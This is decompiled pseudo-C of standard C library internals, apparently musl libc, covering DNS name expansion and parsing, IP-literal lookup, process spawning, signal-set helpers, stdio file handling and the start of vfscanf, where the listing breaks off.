// ---- wctomb @ 00053f54 ----

int wctomb(char *__s,wchar_t __wchar)

{
  size_t sVar1;
  
  if (__s != (char *)0x0) {
    sVar1 = wcrtomb(__s,__wchar,(mbstate_t *)0x0);
    return sVar1;
  }
  return 0;
}

// ---- dn_expand @ 00053f80 ----

byte * dn_expand(int param_1,byte *param_2,byte *param_3,byte *param_4,int param_5)

{
  byte bVar1;
  byte *pbVar2;
  byte *pbVar3;
  uint uVar4;
  byte *pbVar5;
  byte *pbVar6;
  byte *pbVar7;
  int iVar8;
  byte *pbVar9;
  
  if ((param_3 != param_2) && (0 < param_5)) {
    pbVar7 = param_4 + param_5;
    if (0xfe < param_5) {
      pbVar7 = param_4 + 0xfe;
    }
    pbVar2 = (byte *)0xffffffff;
    pbVar3 = param_3;
    pbVar6 = param_4;
    for (iVar8 = 0; iVar8 < (int)param_2 - param_1; iVar8 = iVar8 + 2) {
      bVar1 = *pbVar3;
      if ((bVar1 & 0xc0) == 0) {
        if (bVar1 == 0) {
          *pbVar6 = 0;
          if ((int)pbVar2 < 0) {
            pbVar2 = pbVar3 + (1 - (int)param_3);
          }
          return pbVar2;
        }
        pbVar5 = param_4;
        if (pbVar6 != param_4) {
          pbVar5 = pbVar6 + 1;
          *pbVar6 = 0x2e;
        }
        pbVar9 = pbVar3 + 1;
        uVar4 = (uint)*pbVar3;
        if ((int)param_2 - (int)pbVar9 <= (int)uVar4) {
          return (byte *)0xffffffff;
        }
        pbVar6 = pbVar5 + uVar4;
        pbVar3 = pbVar9;
        if ((int)pbVar7 - (int)pbVar5 <= (int)uVar4) {
          return (byte *)0xffffffff;
        }
        while (pbVar5 != pbVar6) {
          *pbVar5 = *pbVar3;
          pbVar5 = pbVar5 + 1;
          pbVar3 = pbVar3 + 1;
        }
        pbVar3 = pbVar9 + uVar4;
      }
      else {
        if (param_2 == pbVar3 + 1) {
          return (byte *)0xffffffff;
        }
        uVar4 = (bVar1 & 0x3f) << 8 | (uint)pbVar3[1];
        if ((int)pbVar2 < 0) {
          pbVar2 = pbVar3 + (2 - (int)param_3);
        }
        pbVar3 = (byte *)(param_1 + uVar4);
        if ((int)param_2 - param_1 <= (int)uVar4) {
          return (byte *)0xffffffff;
        }
      }
    }
  }
  return (byte *)0xffffffff;
}

// ---- __dns_parse @ 00054094 ----

undefined4 __dns_parse(int param_1,int param_2,code *param_3,undefined4 param_4)

{
  undefined4 uVar1;
  byte *pbVar2;
  byte *pbVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  
  if (param_2 < 0xc) {
    return 0xffffffff;
  }
  if ((*(byte *)(param_1 + 3) & 0xf) == 0) {
    pbVar2 = (byte *)(param_1 + 0xc);
    iVar4 = (uint)*(byte *)(param_1 + 4) * 0x100 + (uint)*(byte *)(param_1 + 5);
    iVar7 = (uint)*(byte *)(param_1 + 6) * 0x100 + (uint)*(byte *)(param_1 + 7);
    if ((uint)(iVar4 + iVar7) < 0x41) {
      while( true ) {
        iVar4 = iVar4 + -1;
        iVar5 = (int)pbVar2 - param_1;
        if (iVar4 == -1) break;
        while( true ) {
          uVar6 = (uint)*pbVar2;
          if ((param_2 <= iVar5) || (0x7e < uVar6 - 1)) break;
          iVar5 = (int)(pbVar2 + 1) - param_1;
          pbVar2 = pbVar2 + 1;
        }
        if (((0xc1 < uVar6) || ((uVar6 == 0xc1 && (pbVar2[1] == 0xff)))) ||
           ((byte *)(param_1 + param_2 + -6) < pbVar2)) goto LAB_000540a8;
        pbVar2 = pbVar2 + (uVar6 != 0) + 5;
      }
      while (iVar7 = iVar7 + -1, iVar7 != -1) {
        do {
          pbVar3 = pbVar2;
          uVar6 = (uint)*pbVar3;
          if (param_2 <= (int)pbVar3 - param_1) break;
          pbVar2 = pbVar3 + 1;
        } while (uVar6 - 1 < 0x7f);
        if ((0xc1 < uVar6) ||
           (((uVar6 == 0xc1 && (pbVar3[1] == 0xff)) ||
            (uVar6 = (uint)(uVar6 != 0), (byte *)(param_1 + param_2 + -6) < pbVar3))))
        goto LAB_000540a8;
        iVar4 = (uint)pbVar3[uVar6 + 9] * 0x100 + (uint)pbVar3[uVar6 + 10];
        if ((byte *)(param_1 + param_2) < pbVar3 + iVar4 + uVar6 + 1) goto LAB_000540a8;
        iVar5 = (*param_3)(param_4,pbVar3[uVar6 + 2],pbVar3 + uVar6 + 0xb,iVar4,param_1);
        if (iVar5 < 0) goto LAB_000540a8;
        pbVar2 = pbVar3 + iVar4 + 10 + uVar6 + 1;
      }
      uVar1 = 0;
    }
    else {
LAB_000540a8:
      uVar1 = 0xffffffff;
    }
  }
  else {
    uVar1 = 0;
  }
  return uVar1;
}

// ---- __lookup_ipliteral @ 000542b0 ----

undefined4 __lookup_ipliteral(undefined4 *param_1,char *param_2,int param_3)

{
  int iVar1;
  char *pcVar2;
  uint uVar3;
  byte bVar4;
  in_addr *__nptr;
  char *__cp;
  size_t __n;
  ulonglong uVar5;
  char acStack_78 [64];
  char local_38;
  byte local_37;
  char *local_28;
  in_addr iStack_24;
  in_addr *local_20;
  
  local_20 = &iStack_24;
  iVar1 = inet_aton(param_2,local_20);
  if (iVar1 < 1) {
    pcVar2 = strchr(param_2,0x25);
    __cp = param_2;
    if ((pcVar2 != (char *)0x0) && (__n = (int)pcVar2 - (int)param_2, (int)__n < 0x40)) {
      __cp = acStack_78;
      memcpy(__cp,param_2,__n);
      __cp[__n] = '\0';
    }
    iVar1 = inet_pton(10,__cp,&local_38);
    if (iVar1 < 1) {
      return 0;
    }
    if (param_3 != 2) {
      memcpy(param_1 + 2,&local_38,0x10);
      *param_1 = 10;
      if (pcVar2 == (char *)0x0) {
        uVar3 = 0;
      }
      else {
        __nptr = (in_addr *)(pcVar2 + 1);
        if ((int)pcVar2[1] - 0x30U < 10) {
          local_20 = __nptr;
          uVar5 = strtoull((char *)__nptr,&local_28,10);
          __nptr = local_20;
        }
        else {
          uVar5 = 0;
          local_28 = pcVar2;
        }
        uVar3 = (uint)uVar5;
        if (*local_28 == '\0') {
          if ((int)(uVar5 >> 0x20) != 0) {
            return 0xfffffffe;
          }
        }
        else {
          if (local_38 == -2) {
            bVar4 = 0x80;
            local_37 = local_37 & 0xc0;
          }
          else {
            bVar4 = 2;
            if (local_38 != -1) {
              return 0xfffffffe;
            }
            local_37 = local_37 & 0xf;
          }
          if (local_37 != bVar4) {
            return 0xfffffffe;
          }
          uVar3 = if_nametoindex((char *)__nptr);
          if (uVar3 == 0) {
            return 0xfffffffe;
          }
        }
      }
      param_1[1] = uVar3;
      return 1;
    }
  }
  else if (param_3 != 10) {
    memcpy(param_1 + 2,local_20,4);
    *param_1 = 2;
    param_1[1] = 0;
    return 1;
  }
  return 0xfffffffe;
}

// ---- __syscall0 @ 000544d0 ----

int __syscall0(int param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  syscall(0);
  if ((param_4 != 0) && (0 < param_1)) {
    param_1 = -param_1;
  }
  return param_1;
}

// ---- dummy @ 000544f4 ----

void dummy(void)

{
  return;
}

// ---- _Fork @ 000544fc ----

void _Fork(void)

{
  char cVar1;
  undefined *puVar2;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  undefined4 in_HW_ULR;
  undefined1 auStack_90 [128];
  
  __block_all_sigs(auStack_90);
  dummy(0xffffffff);
  __lock(PTR___abort_lock_000907e4);
  iVar3 = __syscall0(0xfa2);
  if (iVar3 == 0) {
    iVar5 = getHWRegister(in_HW_ULR);
    uVar4 = __syscall0(0x107e);
    *(undefined4 *)(iVar5 + -0x7060) = uVar4;
    puVar2 = PTR___thread_list_lock_000908ac;
    *(undefined4 *)(iVar5 + -0x7024) = 0;
    *(undefined4 *)puVar2 = 0;
    puVar2 = PTR___libc_00090698;
    *(undefined4 *)(iVar5 + -0x7028) = 0;
    cVar1 = puVar2[3];
    *(int *)(iVar5 + -0x706c) = iVar5 + -0x7070;
    *(int *)(iVar5 + -0x7068) = iVar5 + -0x7070;
    *(undefined4 *)(puVar2 + 4) = 0;
    if (cVar1 != '\0') {
      puVar2[3] = 0xff;
    }
  }
  __unlock(PTR___abort_lock_000907e4);
  dummy(iVar3 == 0);
  __restore_sigs(auStack_90);
  __syscall_ret(iVar3);
  return;
}

// ---- __syscall0 @ 00054654 ----

int __syscall0(int param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  syscall(0);
  if ((param_4 != 0) && (0 < param_1)) {
    param_1 = -param_1;
  }
  return param_1;
}

// ---- __syscall1 @ 00054678 ----

int __syscall1(int param_1)

{
  syscall(0);
  if ((param_1 != 0) && (0 < param_1)) {
    param_1 = -param_1;
  }
  return param_1;
}

// ---- __syscall2 @ 000546a4 ----

int __syscall2(int param_1)

{
  syscall(0);
  if ((param_1 != 0) && (0 < param_1)) {
    param_1 = -param_1;
  }
  return param_1;
}

// ---- __syscall3 @ 000546d4 ----

int __syscall3(int param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  syscall(0);
  if ((param_4 != 0) && (0 < param_1)) {
    param_1 = -param_1;
  }
  return param_1;
}

// ---- child @ 00054714 ----

void child(int *param_1)

{
  bool bVar1;
  undefined *puVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  int *piVar6;
  __sigset_t *__newmask;
  uint *puVar7;
  int iVar8;
  int *piVar9;
  int iVar10;
  int __signo;
  code *pcVar11;
  int local_140 [35];
  sigset_t sStack_b4;
  int local_34;
  code *local_30;
  
  memset(local_140,0,0x8c);
  puVar7 = (uint *)param_1[0x24];
  iVar8 = param_1[1];
  iVar10 = param_1[0x23];
  close(*param_1);
  __get_handler_set(&sStack_b4);
  __signo = 1;
  local_30 = (code *)PTR___libc_sigaction_000907e8;
  do {
    if ((*puVar7 & 4) == 0) {
LAB_00054810:
      iVar3 = sigismember(&sStack_b4,__signo);
      if (iVar3 != 0) {
        if (__signo - 0x20U < 3) {
          iVar4 = 1;
        }
        else {
          (*local_30)(__signo,0,local_140);
          iVar4 = 0;
          if (local_140[0] == 1) goto LAB_0005485c;
        }
        goto LAB_000547ec;
      }
    }
    else {
      iVar3 = sigismember((sigset_t *)(puVar7 + 2),__signo);
      iVar4 = 0;
      if (iVar3 == 0) goto LAB_00054810;
LAB_000547ec:
      local_140[0] = iVar4;
      (*local_30)(__signo,local_140,0);
    }
LAB_0005485c:
    __signo = __signo + 1;
  } while (__signo != 0x80);
  if ((((*puVar7 & 0x80) != 0) && (local_34 = __syscall0(0xfe2), local_34 < 0)) ||
     (((*puVar7 & 2) != 0 && (local_34 = __syscall2(0xfd9,0,puVar7[1]), local_34 != 0))))
  goto LAB_00054a04;
  if ((*puVar7 & 1) != 0) {
    uVar5 = __syscall0(0xfcf);
    local_34 = __syscall1(0xfce,uVar5,PTR_LAB_0009076c + 0x4678);
    if (local_34 != 0) goto LAB_00054a04;
    uVar5 = __syscall0(0xfb8);
    local_34 = __syscall1(0xfb7,uVar5);
    if (local_34 != 0) goto LAB_00054a04;
  }
  puVar2 = PTR_DAT_0008ffd0;
  if ((iVar10 != 0) && (piVar6 = *(int **)(iVar10 + 8), piVar6 != (int *)0x0)) {
    do {
      piVar9 = piVar6;
      piVar6 = (int *)*piVar9;
    } while ((int *)*piVar9 != (int *)0x0);
    do {
      if (piVar9[3] == iVar8) {
        local_34 = __syscall1(0xfc9,iVar8);
        if (local_34 < 0) goto LAB_00054a04;
        __syscall1(0xfa6);
        iVar8 = local_34;
      }
      if (piVar9[2] - 1U < 5) {
        (*(code *)(self_path + *(int *)(puVar2 + (piVar9[2] - 1U) * 4 + -0x220c) + 0xbe8))();
        return;
      }
      piVar9 = (int *)piVar9[1];
    } while (piVar9 != (int *)0x0);
  }
  __syscall3(0x107c,iVar8,2,1);
  __newmask = (__sigset_t *)(param_1 + 2);
  if ((*puVar7 & 8) != 0) {
    __newmask = (__sigset_t *)(puVar7 + 0x22);
  }
  pthread_sigmask(3,__newmask,(__sigset_t *)0x0);
  pcVar11 = (code *)PTR_execve_00090778;
  if ((code *)puVar7[0x44] != (code *)0x0) {
    pcVar11 = (code *)puVar7[0x44];
  }
  (*pcVar11)(param_1[0x22],param_1[0x25],param_1[0x26]);
  piVar6 = __errno_location();
  local_34 = -*piVar6;
LAB_00054a04:
  iVar10 = -local_34;
  bVar1 = local_34 != 0;
  local_34 = iVar10;
  if (bVar1) {
    do {
      iVar10 = __syscall3(0xfa4,iVar8,&local_34,4);
    } while (iVar10 < 0);
  }
  _exit(0x7f);
}

// ---- posix_spawn @ 00054c4c ----

int posix_spawn(pid_t *__pid,char *__path,posix_spawn_file_actions_t *__file_actions,
               posix_spawnattr_t *__attrp,char **__argv,char **__envp)

{
  __sigset_t *__newmask;
  int iVar1;
  int *piVar2;
  int __pid_00;
  ssize_t sVar3;
  posix_spawnattr_t pStack_228;
  int local_d8;
  int local_d4;
  __sigset_t _Stack_d0;
  char *local_50;
  posix_spawn_file_actions_t *local_4c;
  posix_spawnattr_t *local_48;
  char **local_44;
  char **local_40;
  undefined1 auStack_38 [16];
  int local_28;
  int local_24;
  int local_20 [3];
  
  local_20[0] = 0;
  pthread_setcancelstate(1,&local_24);
  local_50 = __path;
  local_4c = __file_actions;
  if (__attrp == (posix_spawnattr_t *)0x0) {
    __attrp = &pStack_228;
    memset(__attrp,0,0x150);
  }
  local_44 = __argv;
  local_40 = __envp;
  local_48 = __attrp;
  __newmask = (__sigset_t *)memcpy(auStack_38,PTR_DAT_0008ffd0 + -0x21f0,0x10);
  pthread_sigmask(1,__newmask,&_Stack_d0);
  __lock(PTR___abort_lock_000907e4);
  iVar1 = pipe2(&local_d8,0x80000);
  if (iVar1 == 0) {
    __pid_00 = __clone(PTR_LAB_0009076c + 0x4714,&pStack_228,0x4112,&local_d8);
    close(local_d4);
    __unlock(PTR___abort_lock_000907e4);
    iVar1 = -__pid_00;
    if (0 < __pid_00) {
      sVar3 = read(local_d8,local_20,4);
      if (sVar3 == 4) {
        local_28 = 0;
        waitpid(__pid_00,&local_28,0);
        iVar1 = local_20[0];
      }
      else {
        local_20[0] = 0;
        iVar1 = local_20[0];
      }
    }
    local_20[0] = iVar1;
    close(local_d8);
    if ((local_20[0] == 0) && (__pid != (pid_t *)0x0)) {
      *__pid = __pid_00;
    }
  }
  else {
    __unlock(PTR___abort_lock_000907e4);
    piVar2 = __errno_location();
    local_20[0] = *piVar2;
  }
  pthread_sigmask(3,&_Stack_d0,(__sigset_t *)0x0);
  pthread_setcancelstate(local_24,(int *)0x0);
  return local_20[0];
}

// ---- posix_spawnattr_destroy @ 00054ea4 ----

int posix_spawnattr_destroy(posix_spawnattr_t *__attr)

{
  return 0;
}

// ---- posix_spawnattr_init @ 00054eac ----

int posix_spawnattr_init(posix_spawnattr_t *__attr)

{
  memset(__attr,0,0x150);
  return 0;
}

// ---- posix_spawnattr_setflags @ 00054ee4 ----

int posix_spawnattr_setflags(posix_spawnattr_t *_attr,short __flags)

{
  int iVar1;
  undefined2 in_register_00000014;
  
  iVar1 = 0x16;
  if ((CONCAT22(in_register_00000014,__flags) & 0xffffff00) == 0) {
    *(uint *)_attr = CONCAT22(in_register_00000014,__flags);
    iVar1 = 0;
  }
  return iVar1;
}

// ---- posix_spawnattr_setsigdefault @ 00054f04 ----

int posix_spawnattr_setsigdefault(posix_spawnattr_t *__attr,sigset_t *__sigdefault)

{
  memcpy(&__attr->__sd,__sigdefault,0x80);
  return 0;
}

// ---- posix_spawnattr_setsigmask @ 00054f3c ----

int posix_spawnattr_setsigmask(posix_spawnattr_t *__attr,sigset_t *__sigmask)

{
  memcpy(&__attr->__ss,__sigmask,0x80);
  return 0;
}

// ---- __restore_rt @ 00054f80 ----

uint __restore_rt(int param_1,int param_2)

{
  uint uVar1;
  uint uVar2;
  
  syscall(0);
  syscall(0);
  uVar2 = param_2 - 1;
  uVar1 = 0;
  if (uVar2 < 0x7f) {
    uVar1 = *(uint *)(param_1 + (uVar2 >> 5) * 4) >> (uVar2 & 0x1f) & 1;
  }
  return uVar1;
}

// ---- __restore @ 00054f88 ----

uint __restore(int param_1,int param_2)

{
  uint uVar1;
  uint uVar2;
  
  syscall(0);
  uVar2 = param_2 - 1;
  uVar1 = 0;
  if (uVar2 < 0x7f) {
    uVar1 = *(uint *)(param_1 + (uVar2 >> 5) * 4) >> (uVar2 & 0x1f) & 1;
  }
  return uVar1;
}

// ---- sigismember @ 00054f90 ----

int sigismember(sigset_t *__set,int __signo)

{
  uint uVar1;
  uint uVar2;
  
  uVar2 = __signo - 1;
  uVar1 = 0;
  if (uVar2 < 0x7f) {
    uVar1 = __set->__val[uVar2 >> 5] >> (uVar2 & 0x1f) & 1;
  }
  return uVar1;
}

// ---- __syscall3 @ 00054fc4 ----

int __syscall3(int param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  syscall(0);
  if ((param_4 != 0) && (0 < param_1)) {
    param_1 = -param_1;
  }
  return param_1;
}

// ---- fdopen @ 00055004 ----

FILE * fdopen(int __fd,char *__modes)

{
  char *pcVar1;
  int *piVar2;
  FILE *__s;
  int iVar3;
  uint uVar4;
  undefined1 auStack_18 [8];
  
  pcVar1 = strchr(PTR_DAT_0008ffd0 + -0x2f90,(int)*__modes);
  if (pcVar1 == (char *)0x0) {
    piVar2 = __errno_location();
    *piVar2 = 0x16;
    __s = (FILE *)0x0;
  }
  else {
    __s = (FILE *)malloc(0x498);
    if (__s != (FILE *)0x0) {
      memset(__s,0,0x90);
      pcVar1 = strchr(__modes,0x2b);
      if (pcVar1 == (char *)0x0) {
        iVar3 = 8;
        if (*__modes != 'r') {
          iVar3 = 4;
        }
        __s->_flags = iVar3;
      }
      pcVar1 = strchr(__modes,0x65);
      iVar3 = 1;
      if (pcVar1 != (char *)0x0) {
        __syscall3(0x107c,__fd,2);
      }
      if (*__modes == 'a') {
        uVar4 = 0x107c;
        syscall(0);
        if (iVar3 != 0) {
          uVar4 = 0xffffef84;
        }
        if (iVar3 != 0) {
          __syscall3(0x107c,__fd,4,uVar4 | 8);
        }
        __s->_flags = __s->_flags | 0x80;
      }
      __s->_IO_save_end = (char *)(__s + 1);
      __s->_markers = (_IO_marker *)0x400;
      *(undefined4 *)&__s->_offset = 0xffffffff;
      __s->_flags2 = __fd;
      if (((__s->_flags & 8U) == 0) &&
         (iVar3 = __syscall3(0xfd6,__fd,0x40087468,auStack_18), iVar3 == 0)) {
        *(undefined4 *)&__s->_offset = 10;
      }
      __s->_IO_buf_end = PTR___stdio_read_000907f8;
      __s->_IO_save_base = PTR___stdio_write_00090954;
      __s->_IO_backup_base = PTR___stdio_seek_000907fc;
      __s->_IO_read_base = PTR___stdio_close_00090800;
      if (PTR___libc_00090698[1] == '\0') {
        *(undefined4 *)&__s->field_0x4c = 0xffffffff;
      }
      __s = (FILE *)__ofl_add(__s);
    }
  }
  return __s;
}

// ---- __fmodeflags @ 00055250 ----

uint __fmodeflags(char *param_1)

{
  char cVar1;
  char *pcVar2;
  uint uVar3;
  
  pcVar2 = strchr(param_1,0x2b);
  uVar3 = 2;
  if (pcVar2 == (char *)0x0) {
    uVar3 = (uint)(*param_1 != 'r');
  }
  pcVar2 = strchr(param_1,0x78);
  if (pcVar2 != (char *)0x0) {
    uVar3 = uVar3 | 0x400;
  }
  pcVar2 = strchr(param_1,0x65);
  if (pcVar2 != (char *)0x0) {
    uVar3 = uVar3 | 0x80000;
  }
  cVar1 = *param_1;
  if (cVar1 != 'r') {
    if (cVar1 == 'w') {
      uVar3 = uVar3 | 0x300;
    }
    else if (cVar1 == 'a') {
      uVar3 = uVar3 | 0x108;
    }
    else {
      uVar3 = uVar3 | 0x100;
    }
  }
  return uVar3;
}

// ---- a_cas @ 00055324 ----

void a_cas(int *param_1,int param_2,int param_3)

{
  SYNC(0);
  if (param_2 == *param_1) {
    *param_1 = param_3;
  }
  SYNC(0);
  return;
}

// ---- __lockfile @ 00055350 ----
undefined4 __lockfile(int param_1)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  undefined4 in_HW_ULR;
  
  iVar3 = getHWRegister(in_HW_ULR);
  uVar4 = *(uint *)(iVar3 + -0x7060);
  if ((*(uint *)(param_1 + 0x4c) & 0xbfffffff) != uVar4) {
    iVar3 = a_cas(param_1 + 0x4c,0);
    if (iVar3 != 0) {
      while (uVar1 = a_cas(param_1 + 0x4c,0,uVar4 | 0x40000000), uVar1 != 0) {
        if (((uVar1 & 0x40000000) != 0) || (uVar2 = a_cas(), uVar2 == uVar1)) {
          syscall(0);
        }
      }
    }
    return 1;
  }
  return 0;
}

// ---- __unlockfile @ 00055488 ----

void __unlockfile(int param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  int iVar1;
  uint uVar2;
  
  SYNC(0);
  uVar2 = *(uint *)(param_1 + 0x4c);
  *(uint *)(param_1 + 0x4c) = 0;
  SYNC(0);
  if ((uVar2 & 0x40000000) != 0) {
    syscall(0);
    iVar1 = 0x108e;
    if (param_4 != 0) {
      iVar1 = -0x108e;
    }
    if (iVar1 == -0x59) {
      syscall(0);
    }
  }
  return;
}

// ---- __overflow @ 00055504 ----

int __overflow(_IO_FILE *param_1,int param_2)

{
  int iVar1;
  byte *pbVar2;
  byte local_10 [8];
  
  local_10[0] = (byte)param_2;
  if ((param_1->_IO_write_base != (char *)0x0) || (iVar1 = __towrite(), iVar1 == 0)) {
    pbVar2 = (byte *)param_1->_IO_write_ptr;
    if (pbVar2 != (byte *)param_1->_IO_write_base) {
      if ((uint)local_10[0] != *(uint *)&param_1->_offset) {
        param_1->_IO_write_ptr = (char *)(pbVar2 + 1);
        *pbVar2 = local_10[0];
        return (uint)local_10[0];
      }
    }
    iVar1 = (*(code *)param_1->_IO_save_base)(param_1,local_10,1);
    if (iVar1 == 1) {
      return (uint)local_10[0];
    }
  }
  return -1;
}

// ---- __stdio_write @ 000555bc ----

int __stdio_write(uint *param_1,undefined4 param_2,int param_3,int param_4)

{
  uint uVar1;
  undefined4 uVar2;
  uint *puVar3;
  uint uVar4;
  int iVar5;
  uint local_30;
  uint local_2c [4];
  
  local_30 = param_1[7];
  local_2c[0] = param_1[5] - local_30;
  uVar4 = local_2c[0] + param_3;
  iVar5 = 2;
  puVar3 = &local_30;
  local_2c[1] = param_2;
  local_2c[2] = param_3;
  while( true ) {
    syscall(0);
    uVar2 = 0x1032;
    if (param_4 != 0) {
      uVar2 = 0xffffefce;
    }
    uVar1 = __syscall_ret(uVar2,puVar3,iVar5);
    if (uVar1 == uVar4) break;
    if ((int)uVar1 < 0) {
      param_1[4] = 0;
      *param_1 = *param_1 | 0x20;
      param_1[7] = 0;
      param_1[5] = 0;
      if (iVar5 == 2) {
        param_3 = 0;
      }
      else {
        param_3 = param_3 - puVar3[1];
      }
      return param_3;
    }
    uVar4 = uVar4 - uVar1;
    if (puVar3[1] < uVar1) {
      uVar1 = uVar1 - puVar3[1];
      puVar3 = puVar3 + 2;
      iVar5 = iVar5 + -1;
    }
    *puVar3 = *puVar3 + uVar1;
    puVar3[1] = puVar3[1] - uVar1;
  }
  uVar4 = param_1[0xb];
  param_1[7] = uVar4;
  param_1[4] = uVar4 + param_1[0xc];
  param_1[5] = uVar4;
  return param_3;
}

// ---- __toread @ 0005571c ----

int __toread(uint *param_1)

{
  uint uVar1;
  int iVar2;
  
  param_1[0x12] = param_1[0x12] - 1 | param_1[0x12];
  if (param_1[5] != param_1[7]) {
    (*(code *)param_1[9])(param_1,0,0);
  }
  uVar1 = *param_1;
  param_1[4] = 0;
  param_1[7] = 0;
  param_1[5] = 0;
  if ((uVar1 & 4) == 0) {
    param_1[2] = param_1[0xb] + param_1[0xc];
    param_1[1] = param_1[0xb] + param_1[0xc];
    iVar2 = (int)(uVar1 << 0x1b) >> 0x1f;
  }
  else {
    *param_1 = uVar1 | 0x20;
    iVar2 = -1;
  }
  return iVar2;
}

// ---- __towrite @ 000557b0 ----

undefined4 __towrite(uint *param_1)

{
  uint uVar1;
  
  param_1[0x12] = param_1[0x12] - 1 | param_1[0x12];
  if ((*param_1 & 8) != 0) {
    *param_1 = *param_1 | 0x20;
    return 0xffffffff;
  }
  uVar1 = param_1[0xb];
  param_1[7] = uVar1;
  param_1[5] = uVar1;
  param_1[4] = uVar1 + param_1[0xc];
  param_1[2] = 0;
  param_1[1] = 0;
  return 0;
}

// ---- __uflow @ 00055810 ----

int __uflow(_IO_FILE *param_1)

{
  int iVar1;
  uint uVar2;
  byte local_10 [8];
  
  iVar1 = __toread();
  if ((iVar1 == 0) && (iVar1 = (*(code *)param_1->_IO_buf_end)(param_1,local_10,1), iVar1 == 1)) {
    uVar2 = (uint)local_10[0];
  }
  else {
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- __ofl_add @ 0005587c ----

int __ofl_add(int param_1)

{
  int *piVar1;
  int iVar2;
  
  piVar1 = (int *)__ofl_lock();
  iVar2 = *piVar1;
  *(int *)(param_1 + 0x38) = iVar2;
  if (iVar2 != 0) {
    *(int *)(iVar2 + 0x34) = param_1;
  }
  *piVar1 = param_1;
  __ofl_unlock();
  return param_1;
}

// ---- __isspace @ 000558dc ----

bool __isspace(int param_1)

{
  return param_1 == 0x20 || param_1 - 9U < 5;
}

// ---- store_int @ 000558f8 ----

void store_int(int param_1,int param_2)

{
  if ((param_1 != 0) && (param_2 + 2U < 6)) {
    (*(code *)(self_path + *(int *)(PTR_DAT_0008ffd0 + (param_2 + 2U) * 4 + -0x21e0) + 0xbe8))();
    return;
  }
  return;
}

// ---- arg_n @ 00055964 ----

undefined4 arg_n(undefined4 *param_1,uint param_2)

{
  bool bVar1;
  int iVar2;
  uint uVar3;
  
  bVar1 = false;
  for (uVar3 = param_2; 1 < uVar3; uVar3 = uVar3 - 1) {
    bVar1 = true;
  }
  iVar2 = 0;
  if (param_2 != 0) {
    iVar2 = (param_2 - 1) * 4;
  }
  if (bVar1) {
    param_1 = (undefined4 *)((int)param_1 + iVar2);
  }
  return *param_1;
}

// ---- vfscanf @ 000559ac ----

int vfscanf(FILE *__s,char *__format,__gnuc_va_list __arg)

{
  undefined *puVar1;
  undefined *puVar2;
  code *pcVar3;
  int iVar4;
  byte *pbVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  byte *pbVar11;
  uint uVar12;
  void *unaff_s2;
  void *unaff_s3;
  uint uVar13;
  double *pdVar14;
  double dVar15;
  int *local_res8;
  int local_68;
  int local_64;
  byte *local_60;
  int local_50;
  
  local_50 = 0;
  if (-1 < *(int *)&__s->field_0x4c) {
    local_50 = __lockfile();
  }
  if (__s->_IO_read_ptr == (char *)0x0) {
    __toread(__s);
    local_68 = -1;
    if (__s->_IO_read_ptr == (char *)0x0) goto LAB_00055b8c;
  }
  puVar1 = PTR_DAT_0008ffd0;
  local_60 = (byte *)0x0;
  pcVar3 = (code *)(PTR_LAB_0009076c + 0x58dc);
  local_68 = 0;
  uVar13 = 0;
  local_res8 = (int *)__arg;
  while (uVar12 = (uint)(byte)*__format, uVar12 != 0) {
    iVar4 = (*pcVar3)(uVar12);
    pbVar5 = (byte *)__format;
    if (iVar4 == 0) {
      if ((uVar12 != 0x25) || (uVar12 = (uint)((byte *)__format)[1], uVar12 == 0x25)) {
        __shlim(__s);
        if (*__format == 0x25) {
          __format = (char *)((byte *)__format + 1);
          do {
            pbVar5 = (byte *)__s->_IO_read_ptr;
            if (pbVar5 == (byte *)__s->__pad5) {
              uVar12 = __shgetc(__s);
            }
            else {
              __s->_IO_read_ptr = (char *)(pbVar5 + 1);
              uVar12 = (uint)*pbVar5;
            }
            iVar4 = (*pcVar3)(uVar12);
          } while (iVar4 != 0);
        }
        else {
          pbVar5 = (byte *)__s->_IO_read_ptr;
          if (pbVar5 == (byte *)__s->__pad5) {
            uVar12 = __shgetc(__s);
          }
          else {
            __s->_IO_read_ptr = (char *)(pbVar5 + 1);
            uVar12 = (uint)*pbVar5;
          }
        }
        if ((byte)*__format == uVar12) {
          uVar12 = (int)__s->_IO_read_ptr - (int)__s->_IO_save_end;
          uVar7 = uVar12 + *(int *)(__s->_unused2 + 0xc);
          uVar8 = uVar13 + uVar7;
          local_60 = local_60 +
                     (uint)(uVar8 < uVar13) +
                     (uint)(uVar7 < uVar12) + ((int)uVar12 >> 0x1f) + *(int *)(__s->_unused2 + 8);
          goto LAB_00055b78;
        }
        if (-1 < *(int *)__s->_unused2) {
          __s->_IO_read_ptr = __s->_IO_read_ptr + -1;
        }
        if (((int)uVar12 < 0) && (local_68 == 0)) {
          local_68 = -1;
        }
        break;
      }
      pbVar5 = (byte *)__format + 2;
      if (uVar12 == 0x2a) {
        pdVar14 = (double *)0x0;
      }
      else if ((uVar12 - 0x30 < 10) && (((byte *)__format)[2] == 0x24)) {
        pdVar14 = (double *)arg_n(local_res8);
        pbVar5 = (byte *)__format + 3;
      }
      else {
        pbVar5 = (byte *)__format + 1;
        pdVar14 = (double *)*local_res8;
        local_res8 = local_res8 + 1;
      }
      local_64 = 0;
      while( true ) {
        uVar12 = (uint)*pbVar5;
        pbVar11 = pbVar5 + 1;
        if (9 < uVar12 - 0x30) break;
        local_64 = local_64 * 10 + uVar12 + -0x30;
        pbVar5 = pbVar11;
      }
      if (uVar12 == 0x6d) {
        unaff_s3 = (void *)0x0;
        unaff_s2 = (void *)0x0;
        pbVar5 = pbVar11;
      }
      uVar8 = (uint)*pbVar5;
      __format = (char *)(pbVar5 + 1);
      if (uVar8 < 0x6b) {
        if (0x52 < uVar8) {
          pbVar11 = (byte *)0x5f4121;
          if ((1 << (uVar8 - 0x53 & 0x1f) & 0x5f4121U) != 0) goto LAB_00055dfc;
          if (uVar8 == 0x6a) {
LAB_00056070:
            iVar4 = 3;
          }
          else {
            if (uVar8 != 0x68) goto LAB_00056010;
            iVar4 = -1;
